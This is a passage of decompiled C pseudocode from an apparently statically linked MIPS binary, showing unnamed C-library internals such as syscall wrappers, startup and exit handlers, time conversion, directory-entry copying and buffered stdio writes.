  do {
    piVar3 = piVar3 + 1;
    iVar4 = iVar4 + -1;
    *piVar3 = *local_10;
    local_10 = local_10 + 1;
  } while (iVar4 != 0);
  local_res8 = param_3;
  local_resc = param_4;
  (*(code *)PTR_FUN_004693d8)(param_1,piVar2,*(undefined4 *)PTR_DAT_004691dc);
  return;
}

// ---- FUN_00412d30 @ 00412d30 ----
int FUN_00412d30(int param_1)

{
  undefined4 *puVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int local_1b0;
  int local_1ac;
  undefined4 auStack_1a8 [32];
  undefined1 auStack_128 [128];
  undefined1 auStack_a8 [4];
  int local_a4;
  
  iVar2 = 0x20;
  if (param_1 == 0) {
    return 0;
  }
  while (iVar2 = iVar2 + -1, -1 < iVar2) {
    auStack_1a8[iVar2] = 0;
  }
  local_1ac = 0;
  local_1b0 = param_1;
  iVar2 = (*(code *)PTR_FUN_0046917c)(auStack_1a8,0x12);
  if (iVar2 < 0) {
    return -1;
  }
  iVar2 = (*(code *)PTR_FUN_0046912c)(1,auStack_1a8,auStack_128);
  if (iVar2 != 0) {
    return -1;
  }
  iVar2 = (*(code *)PTR_FUN_00468fd8)(auStack_128,0x12);
  iVar3 = 0x20;
  if (iVar2 == 0) {
    while (iVar3 = iVar3 + -1, -1 < iVar3) {
      auStack_1a8[iVar3] = 0;
    }
    iVar2 = (*(code *)PTR_FUN_0046917c)(auStack_1a8,0x12);
    if (iVar2 < 0) {
      return -1;
    }
    iVar2 = (*(code *)PTR_FUN_00468b5c)(0x12,0,auStack_a8);
    if (iVar2 < 0) {
      puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      uVar4 = *puVar1;
      (*(code *)PTR_FUN_0046912c)(3,auStack_128,0);
      *puVar1 = uVar4;
      return -1;
    }
    if (local_a4 == 1) {
      iVar2 = (*(code *)PTR_FUN_00469170)(&local_1b0,&local_1b0);
      puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      uVar4 = *puVar1;
      (*(code *)PTR_FUN_0046912c)(3,auStack_128,0);
      *puVar1 = uVar4;
      goto LAB_00412f1c;
    }
    (*(code *)PTR_FUN_0046912c)(3,auStack_128,0);
  }
  iVar2 = (*(code *)PTR_FUN_00469170)(&local_1b0,&local_1b0);
LAB_00412f1c:
  if (iVar2 == 0) {
    return 0;
  }
  return (uint)(499999999 < local_1ac) + local_1b0;
}

// ---- FUN_00412f70 @ 00412f70 ----

undefined4 FUN_00412f70(uint param_1)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  
  if (param_1 < 0x96) {
    uVar1 = (*(code *)(&_gp_1 + *(int *)(PTR_LAB_00468b50 + param_1 * 4 + 0x21b0)))();
    return uVar1;
  }
  puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar2 = 0x16;
  return 0xffffffff;
}

// ---- FUN_00413120 @ 00413120 ----

void FUN_00413120(uint param_1)

{
  uint local_10;
  int local_c;
  
  local_10 = param_1 / 1000000;
  local_c = (param_1 % 1000000) * 1000;
  (*(code *)PTR_FUN_00469170)(&local_10,0);
  return;
}

// ---- FUN_004131b0 @ 004131b0 ----

undefined * FUN_004131b0(void)

{
  return PTR_DAT_00468b94;
}

// ---- FUN_004131d0 @ 004131d0 ----

void FUN_004131d0(void)

{
  int iVar1;
  
  iVar1 = 0;
  while( true ) {
    iVar1 = iVar1 + -1;
    if (iVar1 == -1) break;
    (**(code **)(PTR_DAT_00468b98 + iVar1 * 4))();
  }
  if (*(code **)PTR_DAT_00468b9c != (code *)0x0) {
    (**(code **)PTR_DAT_00468b9c)();
  }
  if (*(code **)PTR_DAT_00468ba0 != (code *)0x0) {
    (**(code **)PTR_DAT_00468ba0)();
    return;
  }
  return;
}

// ---- FUN_004132a4 @ 004132a4 ----

void FUN_004132a4(int param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_00468b6c)(param_1,1);
  if (iVar1 == -1) {
    iVar1 = (*(code *)PTR_FUN_00468b64)(PTR_LAB_00468b50 + 0xf24,param_2);
    if (iVar1 != param_1) {
      (*(code *)PTR_FUN_00468f84)();
    }
  }
  return;
}

// ---- FUN_0041332c @ 0041332c ----

void FUN_0041332c(void)

{
  if (*(int *)(PTR_00468b48 + -0x24dc) == 0) {
    *(undefined4 *)(PTR_00468b48 + -0x24dc) = 1;
    *(undefined4 *)PTR_DAT_00468e90 = 0x1000;
    if (PTR_FUN_004690d4 != (undefined *)0x0) {
      (*(code *)PTR_FUN_004690d4)();
    }
    if (PTR_FUN_00468ba4 != (undefined *)0x0) {
      (*(code *)PTR_FUN_00468ba4)();
      return;
    }
  }
  return;
}

// ---- FUN_004133b8 @ 004133b8 ----
void FUN_004133b8(code *param_1,int param_2,int *param_3,code *param_4,undefined4 param_5,
                 undefined4 param_6,undefined4 param_7)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 uVar5;
  uint *puVar6;
  int *piVar7;
  code *pcVar8;
  undefined *puVar9;
  undefined1 auStack_98 [52];
  int local_64;
  int local_3c;
  int local_34;
  int local_2c;
  int local_24;
  
  puVar9 = PTR_DAT_004691dc;
  piVar7 = param_3 + param_2;
  *(undefined4 *)PTR_DAT_00469310 = param_7;
  *(undefined4 *)PTR_DAT_00468ba0 = param_6;
  *(int **)puVar9 = piVar7 + 1;
  if (piVar7 + 1 == (int *)*param_3) {
    *(int **)puVar9 = piVar7;
  }
  (*(code *)PTR_FUN_00469208)(auStack_98,0,0x78);
  puVar6 = *(uint **)puVar9;
  do {
    uVar1 = *puVar6;
    puVar6 = puVar6 + 1;
  } while (uVar1 != 0);
  while( true ) {
    uVar1 = *puVar6;
    if (uVar1 == 0) break;
    if (uVar1 < 0xf) {
      (*(code *)PTR_FUN_00469090)(auStack_98 + uVar1 * 8,puVar6,8);
    }
    puVar6 = puVar6 + 2;
  }
  (*(code *)PTR_FUN_00468e24)(auStack_98);
  (*(code *)PTR_FUN_00468ba8)();
  if (local_64 == 0) {
    local_64 = 0x1000;
  }
  *(int *)PTR_DAT_00468e90 = local_64;
  if (local_3c == -1) {
    iVar2 = (*(code *)PTR_FUN_00468dc0)();
    iVar3 = (*(code *)PTR_FUN_00468bac)();
    if (iVar2 == iVar3) {
      iVar2 = (*(code *)PTR_FUN_004691ac)();
      iVar3 = (*(code *)PTR_FUN_00468ff4)();
      if (iVar2 == iVar3) goto LAB_00413568;
    }
  }
  else {
LAB_00413568:
    if ((local_3c == -1) || ((local_3c == local_34 && (local_2c == local_24)))) goto LAB_004135e0;
  }
  pcVar8 = (code *)(PTR_LAB_00468b60 + 0x32a4);
  (*pcVar8)(0,0x20000);
  (*pcVar8)(1,0x20002);
  (*pcVar8)(2,0x20002);
LAB_004135e0:
  *(int *)PTR_PTR_00468bb0 = *param_3;
  *(undefined4 *)PTR_DAT_00468b9c = param_5;
  if (param_4 != (code *)0x0) {
    (*param_4)();
  }
  if (PTR_FUN_00468e48 != (undefined *)0x0) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar4 = 0;
  }
  if (PTR_FUN_00468f3c != (undefined *)0x0) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468f3c)();
    *puVar4 = 0;
  }
  uVar5 = (*param_1)(param_2,param_3,*(undefined4 *)PTR_DAT_004691dc);
  puVar9 = PTR_FUN_00468bb4;
  (*(code *)PTR_FUN_00468bb4)(uVar5);
  if (*(int *)(puVar9 + 0x558c4) != 0) {
    (**(code **)(puVar9 + 0x558c4))(2,*(int *)(puVar9 + 0x55428) + -0x24cc);
    return;
  }
  **(int **)(puVar9 + 0x55a90) = *(int *)(puVar9 + 0x55428) + -0x24cc;
  return;
}

// ---- FUN_00413720 @ 00413720 ----

void FUN_00413720(void)

{
  if (PTR_FUN_00468fe4 != (undefined *)0x0) {
    (*(code *)PTR_FUN_00468fe4)(2,PTR_00468b48 + -0x24cc);
    return;
  }
  *(undefined **)PTR_DAT_004691b0 = PTR_00468b48 + -0x24cc;
  return;
}

// ---- FUN_00413758 @ 00413758 ----

int FUN_00413758(void)

{
  undefined *puVar1;
  int iVar2;
  
  if (PTR_FUN_004690a0 == (undefined *)0x0) {
    iVar2 = *(int *)PTR_DAT_004691b0;
  }
  else {
    iVar2 = (*(code *)PTR_FUN_004690a0)(2);
  }
  puVar1 = PTR_00468b48;
  if (iVar2 == 0) {
    if (PTR_FUN_0046935c == (undefined *)0x0) {
      if (*(int *)(PTR_00468b48 + -0x24d0) == 0) {
        (*(code *)(PTR_LAB_00468b60 + 0x3720))(PTR_00468b48 + -0x24d0);
        *(undefined4 *)(puVar1 + -0x24d0) = 1;
      }
    }
    else {
      (*(code *)PTR_FUN_0046935c)(PTR_00468b48 + -0x24d0,PTR_LAB_00468b60 + 0x3720);
    }
    if (PTR_FUN_004690a0 == (undefined *)0x0) {
      iVar2 = *(int *)PTR_DAT_004691b0;
    }
    else {
      iVar2 = (*(code *)PTR_FUN_004690a0)(2);
    }
    if (iVar2 == 0) {
      iVar2 = (*(code *)PTR_FUN_00469168)(1,200);
      if (iVar2 == 0) {
        if (PTR_FUN_004690a0 != (undefined *)0x0) {
          iVar2 = (*(code *)PTR_FUN_004690a0)(2);
          return iVar2;
        }
        iVar2 = *(int *)PTR_DAT_004691b0;
      }
      else if (PTR_FUN_00468fe4 == (undefined *)0x0) {
        *(int *)PTR_DAT_004691b0 = iVar2;
      }
      else {
        (*(code *)PTR_FUN_00468fe4)(2,iVar2);
      }
    }
  }
  return iVar2;
}

// ---- FUN_00413900 @ 00413900 ----

undefined * FUN_00413900(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)(*(code *)PTR_FUN_00468bb8)();
  puVar2 = PTR_DAT_00468d9c;
  if (puVar1 != PTR_00468b48 + -0x24cc) {
    puVar2 = puVar1 + 0x94;
  }
  return puVar2;
}

// ---- FUN_00413958 @ 00413958 ----

undefined * FUN_00413958(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)(*(code *)PTR_FUN_00468bb8)();
  puVar2 = PTR_DAT_00468d6c;
  if (puVar1 != PTR_00468b48 + -0x24cc) {
    puVar2 = puVar1 + 0x90;
  }
  return puVar2;
}

// ---- FUN_004139b0 @ 004139b0 ----

undefined * FUN_004139b0(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)(*(code *)PTR_FUN_00468bb8)();
  puVar2 = PTR_DAT_00468d88;
  if (puVar1 != PTR_00468b48 + -0x24cc) {
    puVar2 = puVar1 + 0x80;
  }
  return puVar2;
}

// ---- FUN_00413a08 @ 00413a08 ----

undefined * FUN_00413a08(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)(*(code *)PTR_FUN_00468bb8)();
  puVar2 = PTR_DAT_00468e64;
  if (puVar1 != PTR_00468b48 + -0x24cc) {
    puVar2 = puVar1;
  }
  return puVar2;
}

// ---- FUN_00413a60 @ 00413a60 ----

void FUN_00413a60(void)

{
  undefined *puVar1;
  
  if (PTR_FUN_004690a0 == (undefined *)0x0) {
    puVar1 = *(undefined **)PTR_DAT_004691b0;
  }
  else {
    puVar1 = (undefined *)(*(code *)PTR_FUN_004690a0)(2);
  }
  if ((puVar1 != (undefined *)0x0) && (puVar1 != PTR_00468b48 + -0x24cc)) {
    (*(code *)PTR_FUN_00469338)();
    (*(code *)PTR_FUN_00468fc0)();
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(puVar1 + 0x98));
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(puVar1 + 0x9c));
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(puVar1 + 0xa0));
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(puVar1 + 0xbc));
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(puVar1 + 0xac));
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(puVar1 + 0xb0));
    (*(code *)PTR_FUN_00468d34)(puVar1);
    if (PTR_FUN_00468fe4 != (undefined *)0x0) {
      (*(code *)PTR_FUN_00468fe4)(2,0);
      return;
    }
    *(undefined4 *)PTR_DAT_004691b0 = 0;
  }
  return;
}

// ---- FUN_00413be0 @ 00413be0 ----

void FUN_00413be0(undefined4 *param_1)

{
  (*(code *)*param_1)();
  return;
}

// ---- FUN_00413c70 @ 00413c70 ----

void FUN_00413c70(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  undefined4 unaff_s0;
  undefined4 unaff_s1;
  undefined4 unaff_s2;
  undefined4 unaff_s3;
  undefined4 unaff_s4;
  undefined4 unaff_s5;
  undefined4 unaff_s6;
  undefined4 unaff_s7;
  undefined4 unaff_retaddr;
  undefined4 in_f21;
  undefined4 unaff_f20;
  undefined4 in_f23;
  undefined4 unaff_f22;
  undefined4 in_f25;
  undefined4 unaff_f24;
  undefined4 in_f27;
  undefined4 unaff_f26;
  undefined4 in_f29;
  undefined4 unaff_f28;
  undefined4 in_f31;
  undefined4 unaff_f30;
  undefined4 in_fcsr;
  
  param_1[0xe] = in_f21;
  param_1[0xf] = unaff_f20;
  param_1[0x10] = in_f23;
  param_1[0x11] = unaff_f22;
  param_1[0x12] = in_f25;
  param_1[0x13] = unaff_f24;
  param_1[0x14] = in_f27;
  param_1[0x15] = unaff_f26;
  param_1[0x16] = in_f29;
  param_1[0x17] = unaff_f28;
  param_1[0x18] = in_f31;
  param_1[0x19] = unaff_f30;
  *param_1 = unaff_retaddr;
  param_1[1] = param_3;
  param_1[10] = param_4;
  param_1[0xb] = &_gp_1;
  param_1[2] = unaff_s0;
  param_1[3] = unaff_s1;
  param_1[4] = unaff_s2;
  param_1[5] = unaff_s3;
  param_1[6] = unaff_s4;
  param_1[7] = unaff_s5;
  param_1[8] = unaff_s6;
  param_1[9] = unaff_s7;
  puVar1 = PTR_FUN_004691c8;
  param_1[0xc] = in_fcsr;
  (*(code *)puVar1)();
  return;
}

// ---- FUN_00413cf0 @ 00413cf0 ----

undefined4 FUN_00413cf0(undefined4 param_1)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar1 = param_1;
  return 0xffffffff;
}

// ---- FUN_00413d40 @ 00413d40 ----

undefined4 FUN_00413d40(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x10a8;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x10a8;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00413da0 @ 00413da0 ----

undefined4 FUN_00413da0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfab;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfab;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00413e00 @ 00413e00 ----
undefined4 FUN_00413e00(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined1 auStack_a0 [144];
  
  syscall(0);
  uVar2 = 0x100c;
  if (param_4 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)(param_1,auStack_a0);
    *puVar1 = 0x100c;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_00413e90 @ 00413e90 ----

int FUN_00413e90(undefined4 param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  
  iVar2 = (*(code *)PTR_FUN_00468df0)();
  if (0 < iVar2) {
    puVar3 = (undefined4 *)((int)param_2 + iVar2);
    while( true ) {
      puVar1 = PTR_FUN_004690ec;
      if (puVar3 <= param_2) break;
      *param_2 = param_2[1];
      param_2[1] = param_2[3];
      *(undefined1 *)((int)param_2 + 10) = *(undefined1 *)((int)param_2 + 0x12);
      *(ushort *)(param_2 + 2) = *(ushort *)(param_2 + 4);
      (*(code *)puVar1)((int)param_2 + 0xb,(int)param_2 + 0x13,*(ushort *)(param_2 + 4) - 0x13);
      (*(code *)PTR_FUN_004690ec)(param_2,param_2,*(undefined2 *)(param_2 + 2));
      param_2 = (undefined4 *)((int)param_2 + (uint)*(ushort *)(param_2 + 2));
    }
  }
  return iVar2;
}

// ---- FUN_00413f60 @ 00413f60 ----

int FUN_00413f60(undefined4 param_1,undefined4 *param_2,int param_3,int param_4)

{
  undefined *puVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  int iVar6;
  uint uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  int iVar10;
  undefined4 uVar11;
  undefined4 uVar12;
  undefined4 uVar13;
  undefined4 auStack_38 [2];
  
  iVar6 = -(param_3 + 0xeU & 0xfffffff8);
  puVar3 = (undefined4 *)(&stack0xffffffd0 + iVar6);
  syscall(0);
  iVar10 = 0x107b;
  if (param_4 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)(param_1,puVar3);
    *puVar2 = 0x107b;
    iVar10 = -1;
  }
  if (iVar10 == -1) {
    iVar6 = -1;
  }
  else {
    uVar11 = 0xffffffff;
    puVar2 = puVar3;
    puVar9 = param_2;
    uVar13 = 0xffffffff;
    while( true ) {
      puVar1 = PTR_FUN_00469090;
      if ((undefined4 *)((int)puVar3 + iVar10) <= puVar2) break;
      uVar7 = *(ushort *)(puVar2 + 4) + 7 & 0xfffffff8;
      puVar8 = (undefined4 *)((int)puVar9 + uVar7);
      if ((undefined4 *)((int)param_2 + param_3) < puVar8) {
        *(undefined4 *)((int)auStack_38 + iVar6) = 0;
        (*(code *)PTR_FUN_00468bbc)(param_1,(int)puVar2 + 0x13,uVar11);
        if (puVar9 == param_2) {
          puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
          *puVar3 = 0x16;
          return -1;
        }
        break;
      }
      uVar4 = *puVar2;
      uVar12 = puVar2[3];
      uVar11 = puVar2[2];
      puVar9[1] = puVar2[1];
      *puVar9 = uVar4;
      uVar4 = puVar2[2];
      uVar5 = puVar2[3];
      *(short *)(puVar9 + 4) = (short)uVar7;
      puVar9[3] = uVar5;
      puVar9[2] = uVar4;
      *(undefined1 *)((int)puVar9 + 0x12) = *(undefined1 *)((int)puVar2 + 0x12);
      (*(code *)puVar1)((int)puVar9 + 0x13,(int)puVar2 + 0x13,*(ushort *)(puVar2 + 4) - 0x13,uVar13)
      ;
      puVar2 = (undefined4 *)((int)puVar2 + (uint)*(ushort *)(puVar2 + 4));
      puVar9 = puVar8;
      uVar13 = uVar12;
    }
    iVar6 = (int)puVar9 - (int)param_2;
  }
  return iVar6;
}

// ---- FUN_00414130 @ 00414130 ----

undefined4 FUN_00414130(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 local_10 [2];
  
  iVar1 = (*(code *)PTR_FUN_00468bc0)(5,local_10);
  uVar2 = 0x100;
  if (-1 < iVar1) {
    uVar2 = local_10[0];
  }
  return uVar2;
}

// ---- FUN_00414180 @ 00414180 ----

undefined4 FUN_00414180(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0xfd2;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xfd2;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_004141e0 @ 004141e0 ----

undefined4 FUN_004141e0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfcf;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfcf;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00414240 @ 00414240 ----

undefined4 FUN_00414240(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfb8;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfb8;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_004142a0 @ 004142a0 ----

undefined4 FUN_004142a0(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0xfd6;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xfd6;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_00414310 @ 00414310 ----

int FUN_00414310(int param_1)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  
  puVar1 = PTR_DAT_00468e58;
  iVar2 = *(int *)PTR_DAT_00468e58;
  if (iVar2 == 0) {
    iVar2 = (*(code *)PTR_FUN_0046913c)(0);
    if (iVar2 < 0) {
      return -1;
    }
    iVar2 = *(int *)puVar1;
  }
  if (param_1 != 0) {
    iVar3 = (*(code *)PTR_FUN_0046913c)(iVar2 + param_1);
    if (iVar3 < 0) {
      return -1;
    }
    return iVar2;
  }
  return iVar2;
}

// ---- FUN_004143a0 @ 004143a0 ----

undefined4 FUN_004143a0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfcb;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfcb;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00414400 @ 00414400 ----

void FUN_00414400(undefined4 *param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  
  (*(code *)PTR_FUN_00469208)(param_2,0,0xa0);
  uVar1 = *param_1;
  *param_2 = 0;
  param_2[1] = uVar1;
  uVar1 = param_1[4];
  param_2[5] = param_1[5];
  param_2[4] = uVar1;
  param_2[6] = param_1[6];
  param_2[7] = param_1[7];
  param_2[8] = param_1[8];
  param_2[9] = param_1[9];
  uVar1 = param_1[10];
  param_2[10] = 0;
  param_2[0xb] = uVar1;
  uVar1 = param_1[0xe];
  param_2[0xf] = param_1[0xf];
  param_2[0xe] = uVar1;
  param_2[0x16] = param_1[0x16];
  uVar1 = param_1[0x19];
  param_2[0x18] = param_1[0x18];
  param_2[0x19] = uVar1;
  param_2[0x10] = param_1[0x10];
  param_2[0x12] = param_1[0x12];
  param_2[0x14] = param_1[0x14];
  param_2[0x11] = param_1[0x11];
  param_2[0x13] = param_1[0x13];
  param_2[0x15] = param_1[0x15];
  return;
}

// ---- FUN_00414520 @ 00414520 ----

void FUN_00414520(undefined4 *param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  
  (*(code *)PTR_FUN_00469208)(param_2,0,0x98);
  uVar1 = *param_1;
  *param_2 = 0;
  param_2[1] = uVar1;
  param_2[4] = param_1[4];
  param_2[5] = param_1[5];
  param_2[6] = param_1[6];
  param_2[7] = param_1[7];
  param_2[8] = param_1[8];
  uVar1 = param_1[9];
  param_2[10] = 0;
  param_2[0xb] = uVar1;
  param_2[0xd] = param_1[0xc];
  param_2[0x15] = param_1[0x14];
  param_2[0x16] = param_1[0x15];
  param_2[0xf] = param_1[0xe];
  param_2[0x11] = param_1[0x10];
  param_2[0x13] = param_1[0x12];
  param_2[0x10] = param_1[0xf];
  param_2[0x12] = param_1[0x11];
  param_2[0x14] = param_1[0x13];
  return;
}

// ---- FUN_00414640 @ 00414640 ----

undefined * FUN_00414640(void)

{
  return PTR_DAT_00468bc4;
}

// ---- FUN_00414660 @ 00414660 ----

int FUN_00414660(undefined1 *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 local_20;
  undefined4 *local_1c;
  undefined1 auStack_18 [16];
  
  if (param_1 == (undefined1 *)0x0) {
    param_1 = auStack_18;
    param_2 = 0;
  }
  local_1c = &local_20;
  local_20 = param_2;
  iVar1 = (*(code *)PTR_FUN_00469304)(param_1,&local_1c,1,0x10,param_3);
  if (iVar1 == 0) {
    iVar1 = 1;
  }
  return iVar1;
}

// ---- FUN_004146d0 @ 004146d0 ----

void FUN_004146d0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  (*(code *)PTR_FUN_00469304)(param_1,param_2,0xffffffff,param_3,param_4);
  return;
}

// ---- FUN_00414710 @ 00414710 ----

int FUN_00414710(char *param_1,char *param_2,uint param_3,uint param_4)

{
  bool bVar1;
  undefined4 *puVar2;
  char cVar3;
  uint uVar4;
  uint uVar5;
  uint *puVar6;
  int iVar7;
  char acStack_18 [16];
  
  if (param_1 == (char *)0x0) {
    param_4 = 0xffffffff;
  }
  else {
    iVar7 = 1;
    if (param_1 != param_2) {
      bVar1 = param_4 < param_3;
      goto LAB_00414784;
    }
  }
  param_1 = acStack_18;
  iVar7 = 0;
  bVar1 = param_4 < param_3;
LAB_00414784:
  if (bVar1) {
    param_3 = param_4;
  }
  puVar6 = *(uint **)param_2;
  uVar5 = param_3;
  do {
    if (uVar5 == 0) {
LAB_004147d0:
      if (param_1 != acStack_18) {
        *(uint **)param_2 = puVar6;
      }
      return param_3 - uVar5;
    }
    uVar4 = *puVar6;
    puVar6 = puVar6 + 1;
    if (0x7f < uVar4) {
      puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar2 = 0x58;
      return -1;
    }
    cVar3 = (char)uVar4;
    *param_1 = cVar3;
    if (cVar3 == '\0') {
      puVar6 = (uint *)0x0;
      goto LAB_004147d0;
    }
    param_1 = param_1 + iVar7;
    uVar5 = uVar5 - 1;
  } while( true );
}

// ---- FUN_00414800 @ 00414800 ----

uint FUN_00414800(ushort *param_1,char *param_2,uint param_3)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  uVar5 = param_3;
  while( true ) {
    if (uVar5 == 0) {
      return param_3;
    }
    uVar4 = uVar5;
    if ((int)uVar5 < 0) {
      uVar4 = 0x7fffffff;
    }
    iVar2 = (*(code *)PTR_FUN_00468bc8)(*(undefined4 *)(param_1 + 2),param_2,uVar4);
    if (iVar2 < 0) break;
    param_2 = param_2 + iVar2;
    uVar5 = uVar5 - iVar2;
  }
  pcVar3 = *(char **)(param_1 + 4);
  uVar4 = *(int *)(param_1 + 6) - (int)pcVar3;
  *param_1 = *param_1 | 8;
  if (uVar4 != 0) {
    uVar6 = uVar5;
    if (uVar4 <= uVar5) {
      uVar6 = uVar4;
    }
    do {
      cVar1 = *param_2;
      uVar6 = uVar6 - 1;
      *pcVar3 = cVar1;
      param_2 = param_2 + 1;
      if ((cVar1 == '\n') && ((*param_1 & 0x100) != 0)) break;
      pcVar3 = pcVar3 + 1;
    } while (uVar6 != 0);
    *(char **)(param_1 + 8) = pcVar3;
    uVar5 = uVar5 - ((int)pcVar3 - *(int *)(param_1 + 4));
  }
  return param_3 - uVar5;
}

// ---- FUN_00414920 @ 00414920 ----

uint FUN_00414920(int param_1,uint param_2,ushort *param_3)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  
  if ((*param_3 & 0x200) == 0) {
    iVar3 = *(int *)(param_3 + 8);
    if (*(int *)(param_3 + 2) == -2) {
      uVar2 = *(int *)(param_3 + 6) - iVar3;
      uVar1 = param_2;
      if (uVar2 < param_2) {
        uVar1 = uVar2;
      }
      (*(code *)PTR_FUN_00469090)(iVar3,param_1,uVar1);
      *(uint *)(param_3 + 8) = *(int *)(param_3 + 8) + uVar1;
    }
    else if ((uint)(*(int *)(param_3 + 6) - iVar3) < param_2) {
      if ((iVar3 == *(int *)(param_3 + 4)) ||
         (iVar3 = (*(code *)PTR_FUN_00468e9c)(param_3,param_1), iVar3 == 0)) goto LAB_00414aac;
      param_2 = 0;
    }
    else {
      (*(code *)PTR_FUN_00469090)(iVar3,param_1,param_2);
      *(uint *)(param_3 + 8) = *(int *)(param_3 + 8) + param_2;
      if ((((*param_3 & 0x100) != 0) &&
          (iVar3 = (*(code *)PTR_FUN_00468e78)(param_1,10,param_2), iVar3 != 0)) &&
         (uVar1 = (*(code *)PTR_FUN_00468e9c)(param_3), uVar1 != 0)) {
        uVar2 = param_2;
        if (uVar1 < param_2) {
          uVar2 = uVar1;
        }
        param_1 = param_1 + (param_2 - uVar2);
        iVar3 = (*(code *)PTR_FUN_004693c8)(param_1,10,uVar2);
        if (iVar3 != 0) {
          iVar3 = (param_1 + uVar2) - iVar3;
          param_2 = param_2 - iVar3;
          *(int *)(param_3 + 8) = *(int *)(param_3 + 8) - iVar3;
        }
      }
    }
    return param_2;
  }
LAB_00414aac:
  uVar1 = (*(code *)PTR_FUN_00468e38)(param_3,param_1,param_2);
  return uVar1;
}

// ---- FUN_00414b00 @ 00414b00 ----

undefined4 FUN_00414b00(ushort *param_1,ushort param_2)

{
  ushort uVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 uVar4;
  
  uVar1 = *param_1;
  if ((uVar1 & param_2) == 0) {
    if ((uVar1 & 0x880) == 0) {
      *param_1 = uVar1 | param_2;
      goto LAB_00414b40;
    }
  }
  else {
LAB_00414b40:
    uVar1 = *param_1;
    if ((uVar1 & 0x20) == 0) {
      if ((uVar1 & 3) == 0) {
LAB_00414bf4:
        uVar1 = *param_1;
        *param_1 = uVar1 | 0x40;
        if ((uVar1 & 0xb00) != 0) {
          return 0;
        }
        *(undefined4 *)(param_1 + 0xe) = *(undefined4 *)(param_1 + 6);
        return 0;
      }
      if (((uVar1 & 4) != 0) ||
